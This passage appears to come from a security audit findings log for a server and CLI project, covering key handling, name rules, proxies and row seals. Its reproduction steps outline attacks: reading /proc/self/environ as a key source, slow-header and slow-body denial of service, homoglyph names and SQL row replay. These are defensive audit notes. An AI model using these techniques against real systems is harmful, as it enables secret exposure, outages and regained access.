- Reproduction: Build the first Containerfile steps with --pull=newer --no-cache --network=none: apk exits 99 on unavailable repositories.
- To close it: Document it and offer an --offline build
- Fix reviewed on iteration/round-2: 770ae229 (F4 review: read only)

### OPS4-11: The CVE suppressions of .grype.yaml no longer match anything, so they can't be told from live ones

- Severity: Info; CONFIRMED
- Status: Accepted (small groups: build tooling only). round-4 fix only on iteration/round-2 (770ae229)
- Scope: Ops
- Relevance: Accept: CVE scan configuration, tooling only
- Where: .grype.yaml
- Reproduction: Syft + Grype on the current image: OpenSSL is 3.5.10-r0, ignoredMatches empty.
- To close it: Remove them, or fail the scan on unused ignore entries
- Fix reviewed on iteration/round-2: 770ae229 (F4 review: held, by reading)

### BLACKBOX4-3: The claim accepts file:///proc/self/environ as the MasterKey source: the key is the stone's environment

- Severity: Low; CONFIRMED; caused by 69da6e0b (miss)
- Status: Accepted (small groups: only the operator with the claim code names the source). code at feature/refactor: MasterKeyFileMode has no pseudo file system refusal
- Scope: Backend
- Relevance: Accept: only the claimer with the claim code (the operator) names the source
- Where: eds-core/.../jce/MasterKeyFileMode.java:61-113; MasterKeyManager claim path
- Reproduction: On a fresh stone POST /api/v1/masterKey with claimCode and url file:///proc/self/environ: 200 MasterKey unlocked.
- To close it: Refuse request-named sources on /proc, /sys, /dev (real path, file store type) and KEY=VALUE text
- Owner decision: pseudo-filesystem refusals also for the starting source? (the owner backlog)
- Fix reviewed on iteration/round-2: 42796025, 03e009c1 (F3 review: held; /dev/shm F3-7 fixed by 03e009c1)

### BLACKBOX4-6: Circle, entry, data and status-key names take other spaces and double spaces inside: unique Circle names have look-alikes

- Severity: Low; CONFIRMED; caused by c03b7113
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (ed39641d, d6e6f09e)
- Scope: Backend
- Relevance: Fix if cheap: look-alike Circle names need a hostile Member; apply the single-space rule of account names to every unique name
- Where: eds-api/.../common/NameRule.java:56, 79, 200
- Reproduction: With "Project Phoenix" existing, createCircle "Project<NBSP>Phoenix" or "Project  Phoenix": 200 each.
- To close it: Apply the account-name space rule (single U+0020) to every unique or identity name
- Fix reviewed on iteration/round-2: ed39641d, d6e6f09e (F2 review: held; Circle look-alikes F2-5 fixed by d6e6f09e)

### BLACKBOX4-7: The name admin, kept for the Stone Administrator, is taken by look-alikes (Cyrillic, fullwidth), also through an invitation

- Severity: Low; CONFIRMED; caused by 5d3f5cd1
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (ed39641d, d6e6f09e); look-alikes documented as not solved in SECURITY.md, "Accepted limits, gathered"
- Scope: Backend
- Relevance: Owner decision: question: keep the reservation of admin and compare it by skeleton, or drop it? Now: case-folded only; a hostile Member is needed
- Where: ProcessMemberManager reserved-name check (create, invite, rename)
- Reproduction: createMember "аdmin" (U+0430) or "ａdmin" (U+FF41): 200; a STANDARD Member invites "аdmin2": 200.
- To close it: Compare the reserved name (and new names against existing) by the UTS #39 skeleton after NFKC
- Owner decision: keep or drop the admin reservation (the owner backlog)
- Fix reviewed on iteration/round-2: ed39641d, d6e6f09e, 22649cb9 (F2 review: held for Cyrillic/fullwidth; dotted-i look-alike F2-5 fixed by d6e6f09e)

### BLACKBOX4-9: Request headers have no deadline: a trickled header keeps a connection for ever

- Severity: Low; CONFIRMED
- Status: Accepted (small groups: sustained outside attacker, temporary; no header deadline in Vert.x). documented limit in SECURITY.md "Slow and idle connections" (header time limit not decided); nginx template at feature/refactor has no client_header_timeout
- Scope: Backend
- Relevance: Accept: needs a sustained outside attacker, temporary; Vert.x has no header deadline; a documented known limit
- Where: HTTP layer settings (EDS_HTTP_IDLE_TIMEOUT); eds-quarkus/.../BodyReceiver.java
- Reproduction: Send "GET /api/v1/version HTTP/1.1, Host, X-a: " then one header byte every 2 s: still open after 40 s.
- To close it: A deadline for the request line and headers (e.g. 10 s) and a cap of connections per source
- Owner decision: header read deadline not possible with current Vert.x, mitigated in proxy templates (the owner backlog)
- Fix reviewed on iteration/round-2: 78d4315d (client_header_timeout in the template; F1 review: closed only by the proxy)

### BLACKBOX4-12: Misleading MasterKey replacement log lines and ERROR lines for client hang-ups

- Severity: Info; CONFIRMED; caused by 69da6e0b, 4afcf2c6
- Status: Partly (9d6f051d); rest: the ERROR lines for client hang-ups, parked fix on iteration/round-2 (78d4315d, fa65b8d9). The start messages are fixed: a take-over whose older version is not retired yet, and a replacement under way, are told as such (MasterKeyRotationTest)
- Scope: Backend
- Relevance: Fix if cheap: left: log client hang-ups at DEBUG
- Where: MasterKeyManager start messages; CommonService "A request which no endpoint answered failed"
- Reproduction: Restart a stone with both sources after the take-over but before retirement: it says the replacement is done; close 16 downloads early: 16 ERROR lines.
- To close it: Log client hang-ups at DEBUG/INFO (the start messages are done)
- Fix reviewed on iteration/round-2: 78d4315d, fa65b8d9 (F1 review: held; F1-3 fixed by fa65b8d9)

### TOPIC1-1: The contract of updateData doesn't say that a target which isn't a folder (or is a feature folder) is refused

- Severity: Low; CONFIRMED; caused by 96ff101f
- Status: Partly (540b6fd9); rest: see details. code at feature/refactor: data.md updateData now lists 'folderId is not a folder' (404) and the feature folder (405); ProcessDataRequest folderId still says 'omit for the Circle's root folder' (wrong for update) and the 405 for a thumbnail/entry is not listed; rest carried by no other id
- Scope: Backend
- Relevance: Fix if cheap: contract text of updateData (data.md, ProcessDataRequest, openapi.json)
- Where: eds-core/.../openapi/operations/data.md:23-37; eds-api/.../requests/ProcessDataRequest.java:123
- Reproduction: PUT /data/{id} with the folderId of a thumbnail answers 404 'is not a folder', with the .chat folder 405; the contract of updateData listed neither.
- To close it: data.md: 404 adds 'folderId isn't a folder', 405 adds feature folder and thumbnail/entry; folderId row 'omit to keep the folder'; regenerate openapi.json; neutral folderId schema text

### TOPIC1-2: A missing target answers differently on update than on add, copy and move, and differently from a non-folder target

- Severity: Info; CONFIRMED; caused by 96ff101f
- Status: Partly (540b6fd9); rest: see details. code at feature/refactor: checkFolder still answers INTEGRITY_WARNING 'No existing Folder could be found.' (409) while add/copy/move answer 404; 540b6fd9 only documents the 409 row (the report's 'document both' option); rest carried by no other id
- Scope: Backend
- Relevance: Fix if cheap: one answer for 'not a usable folder' in checkFolder, or document both
- Where: eds-core/.../managers/ProcessDataManager.java:555-562 (checkFolder) vs :437-441 (findParent)
- Reproduction: updateData with a random folderId answers 409 'No existing Folder could be found.'; addData under the same id answers 404 'is not a folder'.
- To close it: let checkFolder answer null and non-folder with findParent's IDENTIFICATION_WARNING, or document both; one answer for 'not a usable folder' across ADD/UPDATE/COPY/MOVE

### TOPIC1-4 / R6-DATA-5: The other parts of DATA4-4's suggested fix are not in this change (existing bad rows, 23503 answered as retry)

- Severity: Info; SUSPECTED
- Status: Accepted. the owner backlog 'From topic 1': accepted residue, rows moved under a non-folder before the fix stay hidden, no one-off repair (2.0 not live); ConflictFailures still maps 23503 to retry
- Scope: Backend
- Relevance: Accept: 2.0 is not live, no old rows to repair
- Where: eds-core/.../services/ConflictFailures.java:44; no sanity check for rows under a non-folder
- Reproduction: On a database with a row moved under a non-folder before 96ff101f, deleting that row's parent is answered 503 'try again shortly' for ever.
- To close it: decide a one-off check/repair before go-live, or record the residue as accepted
- Re-found in round 6 (R6-DATA-5): `ConflictFailures` answers any 23505 / 23503 as busy (deliberate); the new part is cosmetic: `ProcessDataManager.java :266, :525-527` says "Folder ... not empty" for a file whose thumbnail raced

### T2-1: Tolk sends the passphrase in clear through the proxy of the environment to a plain-http stone that is not on loopback

- Severity: Low; CONFIRMED
- Status: Open. code at feature/refactor: client.go http.Client without Transport (DefaultTransport uses ProxyFromEnvironment), ws.go:205 http.ProxyFromEnvironment also for ws://; also listed as a new finding of this phase
- Scope: Tolk
- Relevance: Owner decision: question: no proxy for plain-http stones, or leave as documented? Now: the environment's proxy is used
- Where: eds-cli/internal/client/client.go:66-69; eds-cli/internal/ws/ws.go:202-250
- Reproduction: With HTTP_PROXY set, tolk login to a stone at http://<LAN address> (--insecure-http): the proxy receives POST .../members/login with the Base64 passphrase; loopback is left out.
- To close it: no proxy for http:// and ws:// stones (Transport.Proxy nil unless https, same in ws.dial), or at least name the proxy in the plain-http warning and document NO_PROXY
- Owner decision: no proxy for plain http, or leave as documented (TOLK.md/RUNNING.md)

### T2-2: ScriptsProxyTest checks four fixed files and narrow URL forms, and does not check the value of --noproxy

- Severity: Low; CONFIRMED; caused by 534ff66c
- Status: Partly (53e543f0); rest: see details. code at feature/refactor: every curl command is a candidate and needs curl -q --noproxy '*' first (value checked; guide code blocks only); still a fixed FILES list of 4, an assumeTrue skip without eds.sh, and one compliant curl on a joined line hides a second; rest carried by no other id
- Scope: Ops
- Relevance: Accept: left: fixed file list and joined curl lines; a test of scripts, tooling only
- Where: eds-core/src/test/.../ScriptsProxyTest.java:44-64
- Reproduction: A new script outside the four files with curl to localhost, or "curl -q --noproxy '*' url1; curl -s http://localhost/..." on one line, keeps the test green.
- To close it: scan all scripts/docs by glob, check each curl invocation on its own, fail instead of skipping in a full checkout

### T3-1: A Session whose lookup checksum was made with the old MasterKey but whose crypto was sealed with the new one is not ended

- Severity: Low; CONFIRMED; caused by 43783696
- Status: Accepted. bad81ed0 pins it in MasterKeyRotationTest and PLAN.md records 'Decided: no code for it' (no old-key ciphertext, unreachable, removed at expiry); RUNNING.md/SECURITY.md say so; retire still checks crypto only
- Scope: Backend
- Relevance: Accept: decided in PLAN.md: no old-key ciphertext, removed at expiry
- Where: eds-core/.../model/CommonDao.java:1028 (removeSessionsNotSealedWith); managers/ProcessMemberManager.java:488,496
- Reproduction: A stone with version 2 loaded and its newer delay passed but not yet switched: a login writes checksum HMAC_v1 and crypto sealed v2; after the retirement the row stays and its token is never found.
- To close it: version the checksum (or derive the HMAC key from writeVersion) and delete in retire where either is old; at least correct PLAN/SECURITY

### T5-1: The upload location matches any method and encoded/dot-segment paths: anonymous slow bodies bypass nginx's buffering and fill the stone's per-source body slots

- Severity: Medium; CONFIRMED; caused by e42c5585 (kept the older method-agnostic content location and gave it the only 1100m)
- Status: Partly (6cdf603a); rest: HTTP4-2. code at feature/refactor: nginx content location has limit_except GET PUT, Caddy @upload is method PUT; the location still matches the normalised path, so a slow PUT via %2f/dot-segment forms is passed on unbuffered, and the stone's shared body slots remain: rest is NEW-8 (HTTP4-2)
- Scope: Backend
- Relevance: Fix if cheap: left: HTTP4-2, the stone's shared body places (the proxy template part is fixed, Ops); closes with the topic 'Simple source-independent limits on slow bodies and downloads'
- Where: accessories/podman/stone:681-736 (Caddy @upload, nginx content location); RUNNING.md:1039-1048
- Reproduction: 33 parallel 1 MiB POSTs at 40 KB/s to /api/v1/data/x/content through the nginx template (EDS_TRUSTED_PROXIES empty), then a login through the proxy: 503 'receiving as many request bodies as it allows'.
- To close it: unbuffered location for PUT only and by the raw URI (else a buffered @api location), Caddy method PUT; say that an untrusted proxy shares 32 body slots among all clients
- Owner decision: trusted-proxy default (the owner backlog policy)
- Fix reviewed on iteration/round-2: fa65b8d9 (F1 review fixes: limit_except GET PUT, Caddy PUT only, the stone refuses a body on the content path for any method but PUT; not re-reviewed)

### TOPIC6-3: 'readable only by its user' does not give the mode or the owner the container needs

- Severity: Low; CONFIRMED (mode 0644) / SUSPECTED (other owner); caused by fa5e8549
- Status: Partly (aa4c4c1d); rest: NEW-10. code at feature/refactor: help and RUNNING say 'owned by the user of the stone it is given to, with mode 600'; stone check (stone:1188-1193) still tests size and mode only, not the owner: rest is NEW-10
- Scope: Ops
- Relevance: Accept: left: NEW-10; operations not yet discussed
- Where: accessories/podman/stone:604,1339-1340; RUNNING.md:272-274; MasterKeyManager.java:269-281
- Reproduction: A root-owned 0600 copy (sudo cp) of masterkey.next is unreadable in the keep-id container: the stone logs 'could not be read' and locks at the take-over; stone check sees nothing.
- To close it: write owner and mode 600 in help and RUNNING; optionally stone check flags a file not owned by $(id -u)

### TOPIC6-6 / R6-CRYPTO-6: Nothing tells the operator early that a stone has a different next source

- Severity: Info; CONFIRMED
- Status: Accepted (small groups: several stones on one database, operations, parked). code at feature/refactor: refreshVersions calls loadWith(row, next) and ignores the result, the status has no next-source value, stone check prints no fingerprint; also listed as a new finding of this phase
- Scope: Ops
- Relevance: Accept: several stones on one database during a MasterKey replacement; operations not yet discussed (the server ERROR in refreshVersions would be Backend)
- Where: accessories/podman/stone:1175-1181 (stone check); MasterKeyManager.java:365-370 (refreshVersions); StatusManager.java:286-287
- Reproduction: Give stone B another masterkey.next than A and rotate on A: B logs nothing and answers 'loads it: try again' until it locks itself at the take-over.
- To close it: fingerprint of masterkey.next in stone check/generate --next to compare; ERROR in refreshVersions when the NEXT row doesn't match; a status value masterKeyNextLoaded
- Fix reviewed on iteration/round-2: 547a3dba (stone check and 'masterkey fingerprint --next' print a fingerprint to compare; F4 review: fingerprint sound; no server ERROR)
- Re-found in round 6 (R6-CRYPTO-6): the same flaw: the take-over does not check that every live stone has the new version (the triage also names OPS4-3)

### NEW-2: Upper-case external ids pass the request pattern, but lookups are case-sensitive: an existing folder is 'not found'

- Severity: Low; CONFIRMED
- Status: Open. code at feature/refactor: ID_PATTERN_REGEX allows A-F and no external id is lower-cased at the boundary (grep for toLowerCase on ids: none); severity judged here, not by a report
- Scope: Backend
- Relevance: Fix if cheap: refuse upper case in ID_PATTERN_REGEX (or lower-case ids at the boundary)
- Where: eds-api/.../common/Constants.java:73 (ID_PATTERN_REGEX allows A-F)
- Reproduction: updateData with the folderId of an existing folder written in upper case answers 409 'No existing Folder could be found.'; the same on every operation.
- To close it: refuse upper case in ID_PATTERN_REGEX, or normalise ids to lower case at the boundary

### NEW-3: tolk mv with a new name sends a move and then a separate rename: not atomic

- Severity: Low; CONFIRMED
- Status: Open. code at feature/refactor: mv sends UpdateData{FolderID} (or MoveData) and then a separate UpdateData{DataName}; a name check before it narrows but doesn't close the gap; severity judged here, not by a report
- Scope: Tolk
- Relevance: Fix if cheap: send one UpdateData with FolderID and DataName
- Where: eds-cli/internal/commands/files.go:375-398
- Reproduction: tolk mv room/a.txt room/folder/b.txt while another client creates folder/b.txt: the move succeeds, the rename fails, the file stays moved as a.txt.
- To close it: in one room send one UpdateData with FolderID and DataName together

### NEW-5: The stone script's apiUrl with an IPv6 bind address builds an invalid URL (no brackets)

- Severity: Low; CONFIRMED
- Status: Accepted (small groups: operations, parked). code at feature/refactor: apiUrl echoes http://$(localAddress):$(port)/api/v1 and localAddress maps only 0.0.0.0 and empty; '::1' gives http://::1:8080 and '::' is not mapped to loopback; read only, severity judged here, not by a report
- Scope: Ops
- Relevance: Accept: stone script with an IPv6 bind address; operations not yet discussed
- Where: accessories/podman/stone:150-164 (bindAddress, localAddress, apiUrl)
- Reproduction: STONE_BIND=::1, then stone masterkey load: curl is given http://::1:8080/api/v1/masterKey, which is not a valid URL.
- To close it: bracket IPv6 literals in apiUrl, and map '::' to a loopback address in localAddress

### NEW-6 / R5-CRYPTO-7 / R6-CRYPTO-3: An invitation issued behind the flip on a stone that has not switched keeps an old-version HMAC salt: the invitee can't join and the name is blocked for 7 days

- Severity: Low; CONFIRMED
- Status: Accepted (small groups: several stones on one database during a MasterKey replacement; nothing lost). code at feature/refactor: retire only deletes Sessions (removeSessionsNotSealedWith); pending invitations are ended at the flip only; severity from the topic 3 review (Low)
- Scope: Backend
- Relevance: Accept: needs several stones on one database during a MasterKey replacement; nothing lost, a new invitation after expiry
- Where: eds-core/.../managers/ProcessMemberManager.java:329; MasterKeyRotationManager.java:404-420 (retire)
- Reproduction: After the flip, on a stone still at version 1, invite a new name; after the switch the acceptance answers 'The given invitation is invalid.' and a new invitation is refused until the old one expires.
- To close it: at the retirement also end pending invitations made behind the flip (version the salt), or repeat the flip's end of invitations
- Re-found in round 5 (R5-CRYPTO-7; reviewer: the MasterKey replacement work, so a miss of it, here already known as NEW-6): the same window, SUSPECTED from `MasterKeyRotationManager.flip/retire`, `anewMember` and `ProcessMemberManager.invitedAccount:335`, `invitationMatches:1003`; the reviewer's fix: `retire` also ends pending invitations created after the flip time, or accept both HMAC versions while two are loaded. RUNNING.md describes the same window for Sessions but not for invitations.
- Re-found in round 6 (R6-CRYPTO-3): the same flaw (`ProcessMemberManager :335`, `:1003`); the reviewer's fix is in the row: end the invitations again at `retire`

### NEW-7: Values sealed by request paths behind the flip are covered only up to the retire commit: one which commits >90 s after the flip stays unreadable

- Severity: Low; SUSPECTED
- Status: Open. code at feature/refactor: retire checks stale(current) once in its transaction, nothing refuses or reseals a later old-version write; the topic 3 review found no request path that seals these and commits that late; severity judged here, not by a report
- Scope: Backend
- Relevance: Fix if cheap: no request path is known that commits >90 s after the flip; check stale again after the retirement (or refuse a retired version at flush); becomes Blocks if such a path is found
- Where: MasterKeyRotationManager.java:404-420 (retire); members salt/private_key/recovery_key, trustee/invitation circle_key, row seals
- Reproduction: A request transaction which sealed a Trustee circle_key with version 1 before its stone switched, and commits after the retirement, leaves a row the stone can't read.
- To close it: refuse at flush a seal with a retired version, or check stale again after the retirement

### NEW-10: stone check does not test the owner of masterkey.next: a copy owned by another user is unreadable in the container and the stone runs without a next source

- Severity: Low; SUSPECTED
- Status: Accepted (small groups: operations, parked). code at feature/refactor: stone check tests [[ -s ]] and find -perm /077 only, no owner test; severity judged here, not by a report (TOPIC6-3's Low)
- Scope: Ops
- Relevance: Accept: stone check of the file owner; operations not yet discussed
- Where: accessories/podman/stone:1188-1193 (check); eds-core/.../managers/MasterKeyManager.java:269-281
- Reproduction: sudo cp a 0600 next file into the instance home and stone restart: the log says 'The source of the next MasterKey could not be read', stone check reports it OK, the stone locks at the take-over.
- To close it: stone check flags a masterkey.next not owned by $(id -u), with the chown to-do

### TOPIC8-1: eds_metadata.circle_id and parent_id are not sealed: a Data Object can be moved into a shared Circle by a database writer

- Severity: Medium; CONFIRMED (found by the narrow review of the Circle-name seal, topic 8)
- Status: Open
- Scope: Backend
- Relevance: Owner decision: the attack needs a database writer who is also a Trustee of a Circle that the victim shares (an insider with database access); closing it is a schema change (a row seal column on eds_metadata), which is cheap now and needs a migration after go-live
- Where: eds-core/.../model/entities/MetadataEntity.java (no seal); ProcessDataManager.java (UPDATE with content takes the Circle and the secret from the row's circle_id), UploadDataManager.java (streamed upload, the same)
- Reproduction: `UPDATE eds_metadata SET circle_id = <Work> WHERE external_id = '<doc>'` for a Data Object of the private Circle Family, leaving parent_id in Family's tree; the object stays listed in Family for a Member who is a Trustee of both; when that Member replaces its content, the stone encrypts it with the Circle Secret of Work, and the accomplice reads it. Old content stays unreadable there.
- To close it: a row seal on eds_metadata covering id, circle_id, parent_id, type, external_id and the names (the same pattern as the other row seals; schema change; reseal; replacement job; test data); a reviewed variant exists on iteration/round-2 (61d72185, sealed eds_metadata and eds_datatypes). SECURITY.md states this as a known open gap ("A known open gap: where a Data Object is").

### TOPIC9-1: A Member deletion at the same moment as a Circle deletion can answer DATABASE_ERROR

- Severity: Low; CONFIRMED by reading (found while fixing the flaky RotationLockOrderPostgresTest, topic 9)
- Status: Accepted (small groups: rolled back, nothing damaged)
- Scope: Backend
- Relevance: Accept: needs a Member deletion and a Circle deletion in the same moment; the answer is a refusal after a rollback, nothing is damaged
- Where: CommonDao.findList (turns the failed eager load into DATABASE_ERROR); ProcessMemberManager (delete of a Member)
- To close it: pass over a Circle which is gone between the trustee query and its load (answer busy and let the caller retry)

### TOPIC10-1 / TOPIC10-2: A rotation end during a long write stalls the Circle's other writes and the long write loses the deadlock (PostgreSQL)

- Severity: Medium; CONFIRMED (found by the narrow review of topic 10; TOPIC10-2 existed before the change, TOPIC10-1 is how the DATA-6 fix shows for a long copy or move)
- Status: Open
- Scope: Backend
- Relevance: Fix if cheap: needs a long write and a Circle Secret rotation ending in the same period (rare in a small group); nothing is lost, the long write is answered busy (no database text) and is resent
- Where: RotationManager.java:269-296 (end: Circle lock, update of every Trustee row, deleteKey waits for the write's key share); UploadDataManager.java; ProcessDataManager (copy, move: target Trustee row hold); documented in PLAN.md 'A known limit: a long write when the rotation ends (PostgreSQL)' and RUNNING.md (rotation)
- Reproduction: a 2 MB upload at 66 KB/s into a Circle, one rotateCircle at t=2 s: after the 5 s grace the end waits for the upload, another Member's add waits 23 s, updateCircle 22 s, then the upload is answered busy.
- To close it: the end skips a Circle which has an uncommitted writer (FOR UPDATE SKIP LOCKED on the retiring key row and a later round), as the parked 58710626 did; or accept the documented limit.

### TOPIC10-7: SanityManager puts the exception text into an INTEGRITY_ERROR answer

- Severity: Info; SUSPECTED (found while fixing TOPIC10-3; not looked into)
- Status: Open
- Scope: Backend
- Relevance: Fix if cheap: answers of the Stone Administrator's sanity check only
- Where: SanityManager.java:183, 215
- To close it: answer with a fixed text and keep the exception in the log.

### R5-AUTHZ-4 / R6-AUTHZ-3: A pending invitation into a Circle is deleted silently when the Circle Secret rotates; the invitee's acceptance succeeds without the Circle

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, authz reviewer
- Scope: Backend
- Relevance: Fix if cheap: a rotation is frequent (every leaving or removed Trustee, a deleted account, the yearly one) and an invitation lasts 7 days, so it happens in normal use; nothing leaks, access is lost without anybody knowing; the cheap fix tells the acceptor and the inviter (proposal of 2026-12-03; the owner may overrule)
- Where: RotationManager (start of a rotation, log "N pending invitations into it were deleted"); ProcessMemberManager.processInvitation (~:700, `grant.getKey().getStatus() != ACTIVE` -> delete)
- Reproduction: PoC authz/t16.py: alice invites `latecomer` into Fam, then rotateCircle; latecomer accepts: 200 "successfully processed", recovery code issued, login works, `fetchCircles` is empty.
- To close it: Tell the acceptor in the answer that the access to the Circle ended with a rotation and to ask the administrator again, and mark the invited account for the inviter (the token is not known at the rotation, so the grants cannot be re-wrapped).
- Re-found in round 6 (R6-AUTHZ-3): the same flaw (the reviewer rated it Medium; the row keeps Low: no access widening, a lost room, the administrator can add again)

### R5-AUTHZ-6: An administrator who alters a pending invitation to ADMIN gives the holder of the token administration

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, authz reviewer
- Scope: Backend
- Relevance: Fix if cheap: needs a deliberate or mistaken action of an administrator (the ID of a pending account is in the Member list); it breaks the rule "an invitation never makes an administrator" until it is accepted (proposal of 2026-12-03; the owner may overrule)
- Where: ProcessMemberManager.alterMember (~:560) against the inviteMember Javadoc and its comment "a link which falls into the wrong hands must not give more than that"
- Reproduction: PoC authz/t20.py: invite `pending-one`; alterMember -> ADMIN answers 200; the token holder accepts, logs in and `createMember` works as an administrator.
- To close it: Refuse `alterMember` (and everything else which needs keys) on an account with the invitation marker (`refusePendingInvitation`), or set the role at the acceptance.

### R5-AUTHZ-7: Every user-triggered rotation of a Circle Secret runs twice

- Severity: Low; CONFIRMED; unknown cause (not bisected)
- Status: Open. round 5, authz reviewer
- Scope: Backend
- Relevance: Fix if cheap: double CPU and I/O (every object is re-encrypted twice), a second window with a retiring secret, no data risk; compare exact starts or version ids (proposal of 2026-12-03; the owner may overrule)
- Where: RotationManager.end (~:300, `again = (due != null) && !due.isBefore(rotation.started().truncatedTo(SECONDS))`); ProcessCircleManager.rotateCircle (:324 sets due to now); ProcessTrusteeManager.removeTrustee (:347); ProcessMemberManager.lockAndMarkCircles (:932)
- Reproduction: PoC authz/t16.py (log of the throwaway stone): one rotateCircle gives "is run by this stone", "rotated", "every Data Object is on the new secret" (+5 s), "rotated; 0 pending invitations deleted", "every Data Object ..." (+10 s): two complete rotations. The due date of the request, in whole seconds, equals the start of the job truncated to seconds, so the same-moment case ("an extra rotation is better than one too few") is the normal case.
- To close it: Compare against the exact start with the stored due at least a second later, or let the job record which due it consumed and compare ids or versions instead of times.

### R5-CRYPTO-1: Row seals have no freshness: an old sealed row put back with SQL is accepted (a removed or demoted Member regains access, also to data written after the removal)

- Severity: Medium; CONFIRMED; long-standing (the row-seal design)
- Status: Open. round 5, crypto reviewer. SECURITY.md ("What a database writer can still do", "Accepted limits") already lists the replay of an older valid row, deletion and the restore of an older database as limits; what it does not say is below
- Scope: Backend
- Relevance: Owner decision: question: accept the documented limit, or add freshness (an epoch row sealed with the MasterKey and bumped with each authority change, or a manifest with a version per row, the same mechanism as TOPIC8-1)? A change of the covered rows is a schema and model change: decide before go-live. Recommendation: accept for 2.0, and write the whole limit down (RUNNING.md, the RowSeal Javadoc, and in SECURITY.md that a resurrected row of a removed Member is not inert: the rotation set by the removal wraps the new Circle Secret for it) (proposal of 2026-12-03; the owner may overrule)
- Where: eds-core/.../jce/RowSeal.java:58-260 (input is table, own id and columns, nothing that changes per write); model/entities/Sealed.java, RowSealListener.java:62-72 (a pure MAC check on load); RUNNING.md "Sealed rows and repairs" ("A row which someone changed with SQL ... fails its check")
- Reproduction: PoC crypto/t6.py: Alice is ADMIN trustee, row snapshot (`trust_level`, `row_mac`), demoted to READ (403), then `update eds_trustees set trust_level='ADMIN', row_mac='<old>'`: addData and alterTrustee as ADMIN answer 200. crypto/t7.py: carol's `eds_members` and `eds_trustees` rows copied, carol deleted, copies inserted again: she logs in, reads and writes; the rotation set by her removal then wrapped the NEW Circle Secret for the resurrected row. Settings, Circle, feature and entry rows behave the same; the stored content (checksum is an unkeyed hash) could be rolled back too (read, not run).
- To close it: At least state the limit in RUNNING.md and the RowSeal Javadoc (Docs, cheap). To close it: a keyed freshness the SQL writer cannot forge (an `eds_seal_epoch` row sealed with the MasterKey, bumped in the transaction of each authority change; or a Merkle-like manifest as for the settings names).
- Owner decision: Accept the replay limit as documented, or freshness before go-live? Recommendation: accept, document fully.

### R5-CRYPTO-2: Changing `eds.crypto.hash.algorithm` makes every stored checksum fail: content reads answer INTEGRITY_ERROR and the sanity state is saved as FAILED

- Severity: Medium; CONFIRMED; long-standing
- Status: Open. round 5, crypto reviewer
- Scope: Backend
- Relevance: Fix if cheap: reversible, no data lost, but it looks like total loss and the FAILED marks stay until each object is read again; cheapest fix: the setting can't be changed (a constant, or refused once data exists), no schema change; storing the algorithm with the checksum is a format change, so decide it before go-live (proposal of 2026-12-03; the owner may overrule)
- Where: Crypto.java:222-231 (`generateChecksum` uses the current setting); managers/FetchDataManager.java:216-249 (compares with the current algorithm, then saves the status); managers/SettingManager.java:243-245, 485 (changeable, SHA_384 allowed); `eds_data.checksum` has no algorithm tag; ContentCopier.copy and the streaming path take the current algorithm
- Reproduction: PoC crypto/t9.py, t10.py: after addData, `eds.crypto.hash.algorithm=SHA_384` (200); fetchData answers 592 "The Encrypted Data Checksum is invalid" and `eds_data.sanity_status` is saved FAILED; the sanitizer keeps it FAILED; SHA_512 again restores reads, FAILED rows stay FAILED until read again or re-checked. A rotation under the other algorithm re-checksums with it while old rows hold the old one.
- To close it: Refuse a change of the setting once data exists (or drop the setting and fix SHA-512); or store the algorithm with the checksum (`SHA-512:<b64>`) and verify with the one named.

### R5-CRYPTO-3 / R6-CRYPTO-4: A Member's `pbe_iterations` (and `pbe_algorithm`) are unsealed and unbounded when read: one SQL update slows every login of the stone

- Severity: Low; CONFIRMED; long-standing
- Status: Open. round 5, crypto reviewer
- Scope: Backend
- Relevance: Fix if cheap: needs a database writer (who can delete as well), but the effect reaches every account; clamp on read now; adding the two columns to the seal changes the covered columns (reseal; do it before go-live) (proposal of 2026-12-03; the owner may overrule)
- Where: MemberEntity.java (sealFields ~363-377 omit `pbeIterations`, `pbeAlgorithm`, `privateKey`); AbstractManager.generateMemberKey (~1233-1246, uses the stored count); the dummy derivation for unknown names (named query `member.findOfHighestPasswordCost`); `Settings.MAX_PBE_ITERATIONS` applies to new passphrases only
- Reproduction: PoC crypto/t11.py: `update eds_members set pbe_iterations=30000000 where name='ytwo'`: a login for an unknown name takes 29.8 s (it equalises with the highest cost in the table), the account's own 29.5 s; a few parallel logins hold every passphrase place for that long. No MasterKey was needed.
- To close it: Read the count through a clamp (`min(stored, MAX_PBE_ITERATIONS)`, refuse below a floor) and add `pbeAlgorithm` and `pbeIterations` to the seal.
- Re-found in round 6 (R6-CRYPTO-4): the same flaw; extension: `eds_masterkey.kdf_iterations` (an unsealed table) has no maximum either (`MasterKey.derive :315` has only a minimum), so one edit hangs the start and `versionOf`; clamp it as well

### R5-CRYPTO-4: The floor for `eds.crypto.pbe.iterations` is 1000: the operator can make every newly set passphrase nearly free to guess offline

- Severity: Low; SUSPECTED (read from the code)
- Status: Open. round 5, crypto reviewer. INPUT-2 (Fixed) bounded the range; the floor of 1000 stayed
- Scope: Backend
- Relevance: Owner decision: question: the floor (the owner list already has "PBKDF2 iteration floor"). Recommendation: a floor of 100000 (default 210000), one constant; the 64-bit passphrase floor keeps the practical risk low (proposal of 2026-12-03; the owner may overrule)
- Where: managers/SettingManager.java:78 (`MIN_PBE_ITERATIONS = 1000`), Settings.getPasswordIterations
- Reproduction: Read: default 210000 (PBKDF2-HMAC-SHA512); a floor of 1000 is accepted and each account keeps the iterations of its passphrase. Would be confirmed by setting 1000 and reading `pbe_iterations` of a new account.
- To close it: A floor of at least 100000 that the operator cannot go under, or a displayed per-account cost.
- Owner decision: Floor of the PBKDF2 iterations: 1000 now; 100000 recommended.

### R5-CRYPTO-6: A sealed value or seal of a MasterKey version which the database names but the stone lacks locks the whole stone, and a database writer can trigger it

- Severity: Low; SUSPECTED (read); caused by 4886af52 (miss: the lock of a stored newer version is the designed answer of that fix)
- Status: Open. round 5, crypto reviewer. R2-CRYPTO-7 / R2-DATA-11 (Fixed) closed the client-supplied and peers values; the stored case locks on purpose
- Scope: Backend
- Relevance: Accept: needs a database writer, who can stop the stone in simpler ways; the lock on a stored value of a newer version is the designed reaction to a stone started without the new source; it lasts until a restart with the right sources (proposal of 2026-12-03; the owner may overrule)
- Where: jce/MasterKey.java:805-838 (`lacksNewer`/`unavailable`: a stored value of a known newer version with no next secret in memory calls `keys().set(null)`); RowSeal.verify (:247-260, a seal "1.3.x"); MasterKeyManager.refreshVersions
